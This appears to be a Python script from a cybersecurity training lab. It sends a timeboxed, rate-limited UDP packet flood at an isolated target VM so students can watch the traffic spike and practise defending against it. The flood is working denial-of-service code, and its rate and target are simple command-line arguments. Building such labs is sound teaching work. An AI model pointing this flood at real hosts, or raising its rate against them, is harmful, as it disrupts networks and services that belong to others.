"""
CyberFort — the attack, as a standalone process.

Runs a timeboxed, RATE-LIMITED UDP packet flood at the target VM and then
exits. It lives in its own process (launched by vm_lab.launch_attack) so the
flood can never starve or crash the Flask web server.

    python flood.py <target_ip> <port> <duration_seconds> [rate_pps] [payload_bytes]

The rate is capped on purpose. The student watches the attack and defends from
the target's own desktop (streamed into the browser over VNC), so the flood
must be a clearly VISIBLE inbound spike WITHOUT saturating the VM — an
unthrottled flood (~95k pps) wedges the guest so hard that its VNC/console dies
and there's nothing left to defend. A few thousand small packets per second is
plainly visible in Task Manager's Ethernet graph while keeping the desktop
usable.

Only ever points at the isolated host-only target; vm_lab checks isolation
before launching it.
"""

import socket
import sys
import time


def main() -> None:
    target_ip = sys.argv[1]
    port = int(sys.argv[2])
    duration = float(sys.argv[3])
    rate = float(sys.argv[4]) if len(sys.argv) > 4 else 2000.0   # packets/sec
    size = int(sys.argv[5]) if len(sys.argv) > 5 else 512         # bytes/packet

    deadline = time.time() + duration
    payload = b"X" * max(1, size)

    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

    # Burst-and-sleep pacing. Windows' sleep granularity is ~15 ms, so we send a
    # small burst then sleep, aiming for ~50 wakeups/sec. That holds the average
    # near `rate` without a tight, CPU-pinning loop.
    wakeups = 50.0
    burst = max(1, int(rate / wakeups))
    interval = burst / rate  # seconds of wall-clock each burst should span

    while time.time() < deadline:
        start = time.perf_counter()
        for _ in range(burst):
            try:
                s.sendto(payload, (target_ip, port))
            except OSError:
                # e.g. ICMP port-unreachable surfacing as a reset — keep going
                pass
        sleep = interval - (time.perf_counter() - start)
        if sleep > 0:
            time.sleep(sleep)

    s.close()


if __name__ == "__main__":
    main()
